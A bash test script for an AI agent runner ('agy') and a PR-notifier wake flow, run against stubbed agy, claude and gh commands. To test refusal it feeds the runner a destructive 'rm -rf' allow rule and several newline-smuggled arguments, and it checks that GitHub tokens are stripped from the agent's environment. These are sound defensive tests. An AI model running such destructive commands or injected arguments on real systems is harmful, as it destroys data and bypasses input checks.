#!/usr/bin/env bash
# Tests for the Antigravity runner (scripts/agy-runner.sh), its harness
# (lib/harness-antigravity.sh) and `pr-notifier wake` end to end, against a
# stubbed agy and claude (#392). Written for macOS's /bin/bash 3.2 as well as
# a newer bash:
#
#   bash plugins/pr-notifier/tests/test-agy-runner.sh
#   PATH="/bin:/usr/bin:<jq's directory>" /bin/bash plugins/pr-notifier/tests/test-agy-runner.sh
set -u

here=$(cd "$(dirname "$0")" && pwd)
plugin=$(cd "$here/.." && pwd)
runner=$plugin/scripts/agy-runner.sh
cli=$plugin/bin/pr-notifier
tmp=$(mktemp -d)
tmp=$(cd -P "$tmp" && pwd -P)
trap 'rm -rf "$tmp"' EXIT

pass=0
fail=0
record() { # record <expected> <label> <got>
	if [ "$3" = "$1" ]; then
		pass=$((pass + 1))
	else
		fail=$((fail + 1))
		printf 'FAIL: %s: expected %s, got %s\n' "$2" "$1" "$3"
	fi
}

# A session running these tests must not lend its identity to them.
unset CLAUDE_CODE_SESSION_ID CLAUDE_SESSION_ID CLAUDE_CONFIG_DIR CLAUDE_TICKET_WORKFLOW_ROOT PR_NOTIFIER_ROOT PR_NOTIFIER_CLI

STUB=$tmp/stub
export STUB HOME=$tmp/home PR_NOTIFIER_HOME=$tmp/state
export PR_NOTIFIER_AGY=$tmp/bin/agy PR_NOTIFIER_AGY_CONFIG=$tmp/agy-config PR_NOTIFIER_AGY_START_WAIT=10 PR_NOTIFIER_AGY_WAKE_RETRY=0
# Linux's temp directory is /tmp, which the runner refuses for its state.
export PR_NOTIFIER_AGY_TMP_OK=1
mkdir -p "$tmp/bin"

# agy: logs its arguments, cwd and environment, prints stream-json as agy -p
# does, then holds the turn until $STUB/release.<n> exists (the nth turn), or
# for at most 20 seconds, and exits $STUB/agy.rc. With --conversation it
# resumes that id, unless $STUB/agy.unknown, which ends at once as agy does
# for an unknown one: no init event, exit 1. $STUB/agy.liar prints a result
# whose status contradicts its exit code.
cat >"$tmp/bin/agy" <<'AGY_EOF'
#!/usr/bin/env bash
n=$(($(cat "$STUB/agy.turns" 2>/dev/null || echo 0) + 1))
echo "$n" >"$STUB/agy.turns"
prompt= conv= args= all="$*" stream_in=
while [ $# -gt 0 ]; do
	case $1 in
	-p) prompt=$2; shift 2 ;;
	--conversation) conv=$2; shift 2 ;;
	--input-format) [ "$2" != stream-json ] || stream_in=1; args="$args $1 $2"; shift 2 ;;
	*) args="$args $1"; shift ;;
	esac
done
# Its whole command line, as ps shows it.
printf '%s\n' "$all" >"$STUB/agy.argv.$n"
# With --input-format stream-json, the prompt is stdin's one user message.
[ -z "$stream_in" ] || prompt=$(head -n 1 | jq -r 'select(.event == "user") | .message.content')
printf '%s' "$prompt" >"$STUB/agy.prompt.$n"
printf '%s\n' "$args" >"$STUB/agy.args.$n"
printf '%s\n' "$conv" >"$STUB/agy.conv.$n"
pwd -P >"$STUB/agy.cwd.$n"
env >"$STUB/agy.env.$n"
if [ -n "$conv" ] && [ -f "$STUB/agy.unknown" ]; then
	printf '{"event":"result","result":{"conversation_id":"%s","status":"ERROR","error":"conversation \\"%s\\" not found"}}\n' "$conv" "$conv"
	echo 'warning: a warning printed first' >&2
	echo "error: conversation \"$conv\" not found" >&2
	echo 'a line after it' >&2
	exit 1
fi
[ -n "$conv" ] || conv=c0ffee00-0000-4000-8000-00000000000$n
# $STUB/agy.badid: an init whose id the runner's pattern refuses.
[ ! -f "$STUB/agy.badid" ] || conv=bad_id_$n
# $STUB/agy.slow: seconds before anything is printed; $STUB/agy.noise: lines
# printed before init; $STUB/agy.noinit: no init event at all.
[ ! -f "$STUB/agy.slow" ] || sleep "$(cat "$STUB/agy.slow")"
i=0
while [ "$i" -lt "$(cat "$STUB/agy.noise" 2>/dev/null || echo 0)" ]; do echo '{"event":"step_update"}'; i=$((i + 1)); done
[ -f "$STUB/agy.noinit" ] ||
	printf '{"event":"init","conversation_id":"%s","init":{"cwd":"%s"}}\n' "$conv" "$(pwd -P)"
printf '{"event":"step_update","step_update":{"text_delta":"SECRET-RESPONSE-TEXT"}}\n'
i=0
while [ ! -f "$STUB/release.$n" ] && [ "$i" -lt 200 ]; do sleep 0.1; i=$((i + 1)); done
rc=$(cat "$STUB/agy.rc" 2>/dev/null || echo 0)
if [ -f "$STUB/agy.liar" ]; then
	if [ "$rc" = 0 ]; then st=ERROR; else st=SUCCESS; fi
	printf '{"event":"result","result":{"conversation_id":"%s","status":"%s"}}\n' "$conv" "$st"
elif [ -f "$STUB/agy.denied" ]; then
	# Print mode cut the turn off: a call auto-denied, and still exit 0 (#418).
	printf '{"event":"result","result":{"conversation_id":"%s","status":"SUCCESS","response":"","denied_actions":[{"action":"command","display_name":"Bash"}]}}\n' "$conv"
elif [ -f "$STUB/agy.text-denied" ]; then
	# A response that merely mentions the field, as text: no cut-off.
	printf '{"event":"result","result":{"conversation_id":"%s","status":"SUCCESS","response":"\\"event\\":\\"result\\" denied_actions","denied_actions":null}}\n' "$conv"
else
	printf '{"event":"result","result":{"conversation_id":"%s","status":"SUCCESS"}}\n' "$conv"
fi
echo 'warning: something on stderr' >&2
exit "$rc"
AGY_EOF

# A stand-in for pr-notifier, for the runner alone: logs each call with the
# CLAUDE_CONFIG_DIR and turn mark it got and exits $STUB/cli.rc, or 1 once
# for $STUB/cli.fail-once.
cat >"$tmp/bin/fake-cli" <<'CLI_EOF'
#!/usr/bin/env bash
printf '%s|cfg=%s|sid=%s|turn=%s\n' "$*" "${CLAUDE_CONFIG_DIR-<unset>}" "${CLAUDE_CODE_SESSION_ID-<unset>}" "${PR_NOTIFIER_AGY_TURN-<unset>}" >>"$STUB/cli.log"
if [ -f "$STUB/cli.fail-once" ]; then rm -f "$STUB/cli.fail-once"; exit 73; fi
exit "$(cat "$STUB/cli.rc" 2>/dev/null || echo 0)"
CLI_EOF

# claude: agents lists $STUB/agents.json; a resume saves its prompt.
cat >"$tmp/bin/claude" <<'CLAUDE_EOF'
#!/usr/bin/env bash
printf '%s|cfg=%s|path=%s\n' "$(printf '%s' "$*" | tr '\n' ' ')" "${CLAUDE_CONFIG_DIR-<unset>}" "$PATH" >>"$STUB/claude.log"
case $1 in
agents) cat "$STUB/agents.json" ;;
--bg)
	n=$(($(cat "$STUB/wakes" 2>/dev/null || echo 0) + 1))
	echo "$n" >"$STUB/wakes"
	# A resume's prompt comes on stdin, with no prompt argument (#354).
	if [ $# -ge 4 ]; then printf '%s' "$4"; else cat; fi >"$STUB/prompt.$n"
	echo "backgrounded · ${3:0:8}"
	;;
esac
CLAUDE_EOF
# gh: nothing to read here; every call fails.
printf '#!/usr/bin/env bash\nexit 1\n' >"$tmp/bin/gh"
chmod +x "$tmp/bin/agy" "$tmp/bin/fake-cli" "$tmp/bin/claude" "$tmp/bin/gh"
export PR_NOTIFIER_CLAUDE=$tmp/bin/claude PR_NOTIFIER_GH=$tmp/bin/gh

SID=aaaaaaaa-1111-2222-3333-444444444444
# The runner's default allow list (the owner's decision on #408), sorted as
# the record keeps it: git and the named gh subcommands, no gh pr merge, no
# bare gh, and no gh api until the guard is current.
DEFAULT_ALLOW='["command(gh issue comment)","command(gh issue create)","command(gh issue edit)","command(gh issue list)","command(gh issue view)","command(gh pr checks)","command(gh pr comment)","command(gh pr create)","command(gh pr diff)","command(gh pr edit)","command(gh pr list)","command(gh pr view)","command(gh repo view)","command(gh run list)","command(gh run view)","command(git)"]'
ws=$tmp/work
state=$PR_NOTIFIER_HOME/antigravity

reset() {
	rm -rf "$PR_NOTIFIER_HOME" "$STUB" "$HOME" "$ws" "$PR_NOTIFIER_AGY_CONFIG"
	mkdir -p "$PR_NOTIFIER_HOME" "$STUB" "$HOME" "$ws"
}
rec() { # rec <handle> [jq args...] <filter>
	local h=$1
	shift
	jq -r "$@" "$state/$h/record.json"
}
turns() { cat "$STUB/agy.turns" 2>/dev/null || echo 0; }
release() { : >"$STUB/release.$1"; } # release <n>: ends the nth agy turn
settled() { # settled <handle> <turns>: waits until that many turns have ended and the runner has let go
	local i=0
	while [ "$i" -lt 200 ]; do
		if [ "$(rec "$1" '.turns')" -ge "$2" ] && [ "$(rec "$1" '.turn == null and .last.spawner_wake != null')" = true ] &&
			[ ! -d "$state/$1/lock" ]; then
			return 0
		fi
		sleep 0.1
		i=$((i + 1))
	done
	echo "settled: timed out on $1" >&2
	return 1
}
woke() { # woke <handle> <n>: waits until turn n's runner has recorded its turn-end wake
	local i=0
	while [ "$i" -lt 200 ] && [ "$(rec "$1" --argjson n "$2" '.last.n == $n and .last.spawner_wake != null')" != true ]; do
		sleep 0.1
		i=$((i + 1))
	done
}
started() { # started <n>: waits until agy's nth turn has started
	local i=0
	while [ "$i" -lt 200 ] && [ "$(turns)" -lt "$1" ]; do sleep 0.1; i=$((i + 1)); done
}
launch() { # launch [args...]: launches with the prompt "first prompt" from $ws, as the fake CLI's caller; its stderr in $tmp/launch.err
	printf 'first prompt' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" launch --dir "$ws" "$@" 2>"$tmp/launch.err"
}

# --- launch ------------------------------------------------------------------------

reset
h=$(launch --name 'r #392: wake' --spawner "$SID")
record 0 'launch: exits 0' "$?"
record yes 'and prints its handle, agy-<8 hex>' "$([[ $h =~ ^agy-[0-9a-f]{8}$ ]] && echo yes || echo no)"
record 'c0ffee00-0000-4000-8000-000000000001|1|r #392: wake' 'its record: the conversation id from init, one turn, its name' \
	"$(rec "$h" '"\(.conversation_id)|\(.turns)|\(.name)"')"
record "$ws|$SID|null" 'the launch directory, and the spawner with no config root (unset)' \
	"$(rec "$h" '"\(.dir)|\(.spawner.session_id)|\(.spawner.config_dir)"')"
record "$DEFAULT_ALLOW" 'its allow list: git and the named gh subcommands' "$(rec "$h" '.allow | tojson')"
record "first prompt

Harness: antigravity
Session handle: $h" 'the first turn gets the prompt from stdin, then the two lines naming the session' "$(cat "$STUB/agy.prompt.1")"
record no "and never in agy's command line, which any local user's ps shows" \
	"$(grep -q -e 'first prompt' -e 'Session handle' "$STUB/agy.argv.1" && echo yes || echo no)"
record yes "which takes it as stream-json, with -p empty" \
	"$(grep -q -- "^-p  --input-format stream-json --output-format stream-json" "$STUB/agy.argv.1" && echo yes || echo no)"
record "$ws" 'and runs in the launch directory' "$(cat "$STUB/agy.cwd.1")"
record yes 'with stream-json and a print timeout' \
	"$(grep -q -- '--output-format stream-json --print-timeout 3600s --settings ' "$STUB/agy.args.1" && echo yes || echo no)"
record "$(jq -cn --arg p "$HOME/.local/bin/pr-notifier" --argjson d "$DEFAULT_ALLOW" '$d
		+ [("wait", "unwait", "subscribe", "unsubscribe", "ping") | "command(\($p) \(.))"] | unique')" \
	"and a settings allow list: the default list and the notifier's stable path for waits, subscriptions and pings only, no gh api" \
	"$(sed 's/.*--settings //' "$STUB/agy.args.1" | jq -c '.permissions.allow')"
record "PR_NOTIFIER_AGY_TURN=$h" "agy's environment marks the turn" "$(grep '^PR_NOTIFIER_AGY_TURN=' "$STUB/agy.env.1")"
record "1|failed: launch refused inside an Antigravity turn" 'launch from inside a turn: refused' \
	"$(out=$(printf x | PR_NOTIFIER_AGY_TURN=$h bash "$runner" launch --dir "$ws"); echo "$?|$out")"
record "1|failed: adopt refused inside an Antigravity turn" 'adopt from inside a turn: refused' \
	"$(out=$(PR_NOTIFIER_AGY_TURN=$h bash "$runner" adopt "$h" --spawner "$SID"); echo "$?|$out")"
record "1|failed: deliver refused inside an Antigravity turn" 'deliver from inside a turn (a prompt of its own, under the target session rules): refused' \
	"$(out=$(printf x | PR_NOTIFIER_AGY_TURN=$h bash "$runner" deliver "$h"); echo "$?|$out")"
record "1|failed: ping refused inside an Antigravity turn" "the runner's ping with the mark set (only the notifier's ping, which drops it, runs it): refused" \
	"$(out=$(printf x | PR_NOTIFIER_AGY_TURN=$h bash "$runner" ping "$h" done); echo "$?|$out")"
record "1|failed: turn refused inside an Antigravity turn" 'turn from inside a turn: refused' \
	"$(out=$(printf x | PR_NOTIFIER_AGY_TURN=$h bash "$runner" turn "$h"); echo "$?|$out")"
record '' 'and no --conversation on the first turn' "$(cat "$STUB/agy.conv.1")"
record true 'running while its turn is' "$(bash "$runner" status "$h" | jq '.running')"
release 1
settled "$h" 1
record 'ok|0|delivered' 'its turn ends: ok from exit 0, and the spawner woken' "$(rec "$h" '"\(.last.result)|\(.last.rc)|\(.last.spawner_wake)"')"
record "wake claude $SID --turn-ended antigravity:$h --result ok --pinged none|cfg=<unset>|sid=<unset>|turn=<unset>" \
	"the turn-end wake: pr-notifier wake claude <spawner> --turn-ended, no Claude session vars and no turn's mark" "$(cat "$STUB/cli.log")"
record false 'not running once it ended' "$(bash "$runner" status "$h" | jq '.running')"
record 1 'status lists every launch' "$(bash "$runner" status | jq length)"
record 700 'its state directory is private' "$(stat -c %a "$state" 2>/dev/null || stat -f %Lp "$state")"
record no 'no message content is kept: neither the prompt nor the response' \
	"$(grep -rq -e 'first prompt' -e SECRET-RESPONSE-TEXT "$state" && echo yes || echo no)"

# The spawner's root, from the launching session.
reset
h=$(CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID GH_ENTERPRISE_TOKEN=dummy-ghe GITHUB_ENTERPRISE_TOKEN=dummy-ghe2 \
	CODESPACES=true CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/tw-env launch --allow 'command(npm test)' --print-timeout 10m)
record "$SID|$tmp/root2" 'the spawner defaults to the launching session, with its root' "$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)"')"
record "$(jq -cn --argjson d "$DEFAULT_ALLOW" '$d + ["command(npm test)"] | unique')|600" '--allow adds rules, --print-timeout is recorded' \
	"$(rec "$h" '"\(.allow | tojson)|\(.print_timeout)"')"
record '' "agy gets none of the launching session's variables" \
	"$(grep -E '^(CLAUDE_CODE_SESSION_ID|CLAUDE_SESSION_ID|CLAUDE_CODE_MESSAGING_SOCKET|CLAUDE_CODE_MESSAGING_TOKEN)=' "$STUB/agy.env.1")"
record '' "nor a GitHub Enterprise token, which gh would send to any host the child names, nor CODESPACES" \
	"$(grep -E '^(GH_ENTERPRISE_TOKEN|GITHUB_ENTERPRISE_TOKEN|CODESPACES)=' "$STUB/agy.env.1")"
record '' "nor the spawner's Claude root or plugin root, which a turn the notifier starts never has (the record keeps the root)" \
	"$(grep -E '^(CLAUDE_CONFIG_DIR|CLAUDE_TICKET_WORKFLOW_ROOT)=' "$STUB/agy.env.1")"
release 1
settled "$h" 1
record "cfg=$tmp/root2" 'and the turn-end wake runs in the spawner root' "$(sed 's/.*|\(cfg=[^|]*\)|.*/\1/' "$STUB/cli.log")"
record "$PATH" "the spawner's own PATH recorded at launch" "$(rec "$h" '.spawner.path')"
h=$(CLAUDE_CONFIG_DIR=$HOME/.claude CLAUDE_CODE_SESSION_ID=$SID launch --spawner "$SID")
record null 'the default root set explicitly counts as unset' "$(rec "$h" '.spawner.config_dir')"
release 2
settled "$h" 1
# A --spawner other than the caller isn't in the caller's root.
SID3=cccccccc-1111-2222-3333-444444444444
h=$(CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID launch --spawner "$SID3")
record "$SID3|null|null" "launch --spawner naming another session: the default root and no PATH, not the caller's" "$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)|\(.spawner.path)"')"
release 3
settled "$h" 1
mkdir -p "$tmp/root3"
h=$(CLAUDE_CONFIG_DIR=$tmp/root2 CLAUDE_CODE_SESSION_ID=$SID launch --spawner "$SID3" --spawner-root "$tmp/root3")
record "$SID3|$tmp/root3" 'and with --spawner-root, that root' "$(rec "$h" '"\(.spawner.session_id)|\(.spawner.config_dir)"')"
release 4
settled "$h" 1

# Refusals.
reset
record 1 'launch: a --dir that is not a directory' "$(printf x | bash "$runner" launch --dir "$ws/nope" >/dev/null; echo $?)"
record 1 'launch: a --spawner that is not a session id' "$(printf x | bash "$runner" launch --dir "$ws" --spawner nope >/dev/null; echo $?)"
record 1 'launch: an --allow that is not a rule' "$(printf x | bash "$runner" launch --dir "$ws" --allow 'rm -rf' >/dev/null; echo $?)"
record 1 'launch: a print timeout under a minute' "$(printf x | bash "$runner" launch --dir "$ws" --print-timeout 5 >/dev/null; echo $?)"
record 2 'launch: no --dir' "$(printf x | bash "$runner" launch 2>/dev/null >/dev/null; echo $?)"
# A value with a newline in it, which grep reads past (#437), and which a
# $(…) would cut from its end: refused, every one, and nothing launched.
nl=$'\n'
mkdir -p "$tmp/ws${nl}x" "$tmp/tw${nl}x"
n0=$(ls "$state" 2>/dev/null | grep -c '^agy-')
record 1 'launch: a --name with a newline in it' "$(printf x | bash "$runner" launch --dir "$ws" --name "a${nl}b" >/dev/null; echo $?)"
record 1 'launch: a --name ending in a newline' "$(printf x | bash "$runner" launch --dir "$ws" --name "a${nl}" >/dev/null; echo $?)"
record 1 'launch: an --allow rule with a newline in it' "$(printf x | bash "$runner" launch --dir "$ws" --allow "command(npm${nl}test)" >/dev/null; echo $?)"
record 1 'launch: a --dir with a newline in it' "$(printf x | bash "$runner" launch --dir "$tmp/ws${nl}x" >/dev/null; echo $?)"
record 1 'launch: a --dir ending in a newline' "$(printf x | bash "$runner" launch --dir "$ws${nl}" >/dev/null; echo $?)"
record 1 'launch: a --plugin-root with a newline in it' "$(printf x | bash "$runner" launch --dir "$ws" --plugin-root "$tmp/tw${nl}x" >/dev/null; echo $?)"
record 1 'launch: a --spawner ending in a newline' "$(printf x | bash "$runner" launch --dir "$ws" --spawner "$SID${nl}" >/dev/null; echo $?)"
record 1 'launch: a --print-timeout ending in a newline' "$(printf x | bash "$runner" launch --dir "$ws" --print-timeout "60${nl}" >/dev/null; echo $?)"
record "$n0" 'and none of them made a session' "$(ls "$state" 2>/dev/null | grep -c '^agy-')"
out=$(printf x | PR_NOTIFIER_AGY_TMP_OK= PR_NOTIFIER_AGY_HOME=/tmp/pr-notifier-agy-test-$$ bash "$runner" launch --dir "$ws")
record "1|no" 'a state directory under /tmp is refused, and not made' \
	"$?|$([ -e "/tmp/pr-notifier-agy-test-$$" ] && echo yes || echo no)"
record yes 'saying why' "$([[ $out == 'failed: '*'under /tmp'* ]] && echo yes || echo no)"
out=$(printf '' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" launch --dir "$ws" 2>"$tmp/launch.err")
record 1 'an empty first prompt: the turn never starts' "$?"
record yes 'and launch says so, with the handle' "$([[ $out == 'failed: agy-'*'exited before its turn started'* ]] && echo yes || echo no)"
record 1 'launch: a --plugin-root that is not a directory' "$(printf x | bash "$runner" launch --dir "$ws" --plugin-root "$tmp/nope" >/dev/null; echo $?)"

# A relative --plugin-root is stored by its real path, as later turns start
# from the notifier's check, at /; a session's root naming a cache directory
# a plugin update has since pruned counts as none.
reset
mkdir -p "$tmp/rel-tw/.claude-plugin"
echo '{"version":"0.49.0"}' >"$tmp/rel-tw/.claude-plugin/plugin.json"
h=$(cd "$tmp" && launch --plugin-root rel-tw)
record "$(cd -P "$tmp/rel-tw" && pwd -P)|0.49.0" 'a relative --plugin-root: stored by its real path, and read' "$(rec "$h" '"\(.plugin_root)|\(.plugin.current)"')"
release 1
settled "$h" 1
h=$(CLAUDE_TICKET_WORKFLOW_ROOT=$tmp/pruned launch)
record null 'a session root naming a directory since pruned: none' "$(rec "$h" '.plugin_root')"
release 2
settled "$h" 1

# A briefing past any argument size limit reaches agy whole, on stdin, and
# never in a command line.
reset
big=$(head -c 300000 /dev/zero | tr '\0' 'x')
h=$(printf '%s' "$big" | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" launch --dir "$ws" 2>"$tmp/launch.err")
record "0|yes|yes" 'a 300,000-character briefing: launched, whole on stdin, not in argv' \
	"$?|$([ "$(head -c 300000 "$STUB/agy.prompt.1")" = "$big" ] && echo yes || echo no)|$([ "$(wc -c <"$STUB/agy.argv.1")" -lt 10000 ] && echo yes || echo no)"
release 1
settled "$h" 1

# --- deliver -------------------------------------------------------------------------

reset
h=$(launch --spawner "$SID")
record 69 'deliver: an unknown handle (its record gone): 69, nothing can wake it' "$(printf x | bash "$runner" deliver agy-00000000 >/dev/null; echo $?)"
printf 'a wake' | bash "$runner" deliver "$h" >/dev/null
record "75|yes" 'deliver while a turn runs: 75, and the wake marked pending' "$?|$([ -f "$state/$h/pending" ] && echo yes || echo no)"
record 1 'and no second turn shares the conversation' "$(turns)"
release 1
settled "$h" 1
record no 'the turn end clears pending' "$([ -f "$state/$h/pending" ] && echo yes || echo no)"
record yes 'and its turn-end wake carries it (the notifier delivers what is held)' "$(grep -c -- "--turn-ended antigravity:$h" "$STUB/cli.log" | grep -qx 1 && echo yes || echo no)"
printf 'pr-notifier wake v1: the session that spawned you woke you, with no text.' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h"
record 0 'deliver with no turn running: 0 once the turn is seen to start' "$?"
record 'pr-notifier wake v1: the session that spawned you woke you, with no text.' 'the wake text is the turn prompt' "$(cat "$STUB/agy.prompt.2")"
record c0ffee00-0000-4000-8000-000000000001 'resuming the conversation (--conversation)' "$(cat "$STUB/agy.conv.2")"
release 2
settled "$h" 2
record 'c0ffee00-0000-4000-8000-000000000001|2' 'the same conversation, two turns' "$(rec "$h" '"\(.conversation_id)|\(.turns)"')"

# Outcomes come from exit codes, never from output text.
echo 1 >"$STUB/agy.rc"
: >"$STUB/agy.liar"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 3
settled "$h" 3
record 'failed|1|warning: something on stderr' 'exit 1 is failed, whatever its result event says (SUCCESS), with stderr first line' \
	"$(rec "$h" '"\(.last.result)|\(.last.rc)|\(.last.error)"')"
record 'wake claude '"$SID"' --turn-ended antigravity:'"$h"' --result failed --pinged none' 'and the turn-end wake says failed' \
	"$(tail -n 1 "$STUB/cli.log" | cut -d'|' -f1)"
echo 0 >"$STUB/agy.rc"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 4
settled "$h" 4
record 'ok' 'exit 0 is ok, whatever its result event says (ERROR)' "$(rec "$h" '.last.result')"
rm -f "$STUB/agy.liar"
echo 3 >"$STUB/agy.rc"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 5
settled "$h" 5
record 'timeout|3' "exit 3 (agy's print timeout) is timeout" "$(rec "$h" '"\(.last.result)|\(.last.rc)"')"
echo 0 >"$STUB/agy.rc"
# An unknown conversation (gone): agy ends at once with no init event.
: >"$STUB/agy.unknown"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record 1 'deliver to a conversation agy no longer has: 1' "$?"
record yes 'saying why' "$([[ $out == *'before it started'*'not found'* ]] && echo yes || echo no)"
rm -f "$STUB/agy.unknown"
settled "$h" 6

# A runner that died mid-turn leaves its lock: the next turn takes it over.
mkdir "$state/$h/lock"
echo 999999 >"$state/$h/lock/pid"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 0 "deliver over a dead runner's lock: 0" "$?"
release 7
settled "$h" 7
# A spawner wake the notifier didn't queue (73) is tried again, twice at
# most, then recorded, not fatal.
echo 73 >"$STUB/cli.rc"
n0=$(grep -c -- '--turn-ended' "$STUB/cli.log")
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 8
settled "$h" 8
record "failed|$((n0 + 3))" "a turn-end wake that keeps answering 73 (not queued) goes three times, and is recorded so" \
	"$(rec "$h" '.last.spawner_wake')|$(grep -c -- '--turn-ended' "$STUB/cli.log")"
echo 0 >"$STUB/cli.rc"
: >"$STUB/cli.fail-once"
n0=$(grep -c -- '--turn-ended' "$STUB/cli.log")
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
release 9
settled "$h" 9
record "delivered|$((n0 + 2))" "one not queued once (73) lands on its second try" \
	"$(rec "$h" '.last.spawner_wake')|$(grep -c -- '--turn-ended' "$STUB/cli.log")"

# A slow start is no failure while the turn runs, and a turn that ran (exit 0
# or 3) counted as started even with no init seen.
echo 2 >"$STUB/agy.slow"
echo 1 >"$STUB/cli.rc"
n0=$(grep -c -- '--turn-ended' "$STUB/cli.log")
out=$(printf 'wake' | PR_NOTIFIER_AGY_START_WAIT=1 PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "0|" 'a turn slower to show init than the wait: 0, since it is running' "$?|$out"
rm -f "$STUB/agy.slow"
release 10
settled "$h" 10
record c0ffee00-0000-4000-8000-000000000001 'and its init is still recorded' "$(rec "$h" '.conversation_id')"
record "failed|$((n0 + 1))" "a turn-end wake the notifier holds (1) goes once: its retries are the notifier's" \
	"$(rec "$h" '.last.spawner_wake')|$(grep -c -- '--turn-ended' "$STUB/cli.log")"
echo 0 >"$STUB/cli.rc"
echo 25 >"$STUB/agy.noise"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 0 'init after other lines: still seen' "$?"
release 11
settled "$h" 11
rm -f "$STUB/agy.noise"
: >"$STUB/agy.noinit"
: >"$STUB/release.12"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 0 'a turn that ran (exit 0) with no init: started' "$?"
settled "$h" 12
rm -f "$STUB/agy.noinit"

# Its launch directory gone: 69, so the notifier drops the session.
mv "$ws" "$ws.moved"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "69|its launch directory is gone" 'deliver to a session whose launch directory is gone: 69' "$?|$out"
record 12 'and no turn starts' "$(turns)"
mv "$ws.moved" "$ws"

# A pruned plugin directory: the turn-end wake goes through the stable path.
mkdir -p "$HOME/.local/bin"
cp "$tmp/bin/fake-cli" "$HOME/.local/bin/pr-notifier"
: >"$STUB/cli.log"
printf 'wake' | PR_NOTIFIER_CLI=$tmp/gone/bin/pr-notifier bash "$runner" deliver "$h" >/dev/null
release 13
settled "$h" 13
record "wake claude $SID --turn-ended antigravity:$h --result ok --pinged none" "a pruned CLI: the turn-end wake runs the stable path's" \
	"$(cut -d'|' -f1 "$STUB/cli.log")"
rm -f "$HOME/.local/bin/pr-notifier"

# A runner killed after recording its turn but before init: no start, so the
# wake stays held (Codex's finding on #408).
echo 5 >"$STUB/agy.slow"
(
	printf 'wake' | PR_NOTIFIER_AGY_START_WAIT=3 PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >"$tmp/dout"
	echo $? >"$tmp/drc"
) &
# Killed once its turn is recorded (a slower machine would otherwise kill it
# before that, a failed start for another reason).
i=0
while { [ ! -s "$state/$h/lock/pid" ] || [ "$(rec "$h" '.turn != null')" != true ]; } && [ "$i" -lt 100 ]; do
	sleep 0.1
	i=$((i + 1))
done
kill -9 "$(cat "$state/$h/lock/pid")" 2>/dev/null
pkill -f "$tmp/bin/agy" 2>/dev/null
wait
rm -f "$STUB/agy.slow"
record "1|yes" 'a runner killed before its turn showed init: a failed start, not a slow one' \
	"$(cat "$tmp/drc")|$(grep -q 'died before its turn showed it started' "$tmp/dout" && echo yes || echo no)"

# A runner killed alone leaves its agy running the turn: the conversation
# stays taken until that agy ends (Codex's second finding on #408).
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 0 'a turn starts' "$?"
kill -9 "$(cat "$state/$h/lock/pid")" 2>/dev/null
sleep 1
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "75|$((n0 + 1))" 'its runner killed, its agy alive: 75, and no second agy' "$?|$(turns)"
# Held past the turn's hard stop (an agy that outlived its alarm, or a pid
# reused after a reboot): a failure, so the wake is retried and reported
# stale in time, never held as busy for good; the lock stays.
touch -t 202001010000 "$state/$h/lock"
out=$(printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h")
record "1|yes|$((n0 + 1))|yes" 'a lock held past its turn hard stop: a failure, saying so, with no second agy, and the lock kept' \
	"$?|$([[ $out == *'past its turn'*'hard stop'* ]] && echo yes || echo no)|$(turns)|$([ -d "$state/$h/lock" ] && echo yes || echo no)"
release "$((n0 + 1))"
i=0
while [ -n "$(pgrep -f "$tmp/bin/agy" 2>/dev/null)" ] && [ "$i" -lt 100 ]; do sleep 0.1; i=$((i + 1)); done
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "0|$((n0 + 2))" 'once that agy ends, the next wake takes the conversation over' "$?|$(turns)"
release "$((n0 + 2))"
settled "$h" "$(rec "$h" '.turns')"
# A plain SIGTERM (wait_start's stop) runs the runner's EXIT trap, which
# keeps the lock while its agy still runs.
n0=$(turns)
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record 0 'another turn starts' "$?"
kill -TERM "$(cat "$state/$h/lock/pid")" 2>/dev/null
sleep 1
printf 'wake' | PR_NOTIFIER_CLI=$tmp/bin/fake-cli bash "$runner" deliver "$h" >/dev/null
record "75|$((n0 + 1))|yes" 'its runner ended by SIGTERM, its agy alive: the lock kept, 75, and no second agy' \
	"$?|$(turns)|$([ -d "$state/$h/lock" ] && echo yes || echo no)"
release "$((n0 + 1))"
i=0
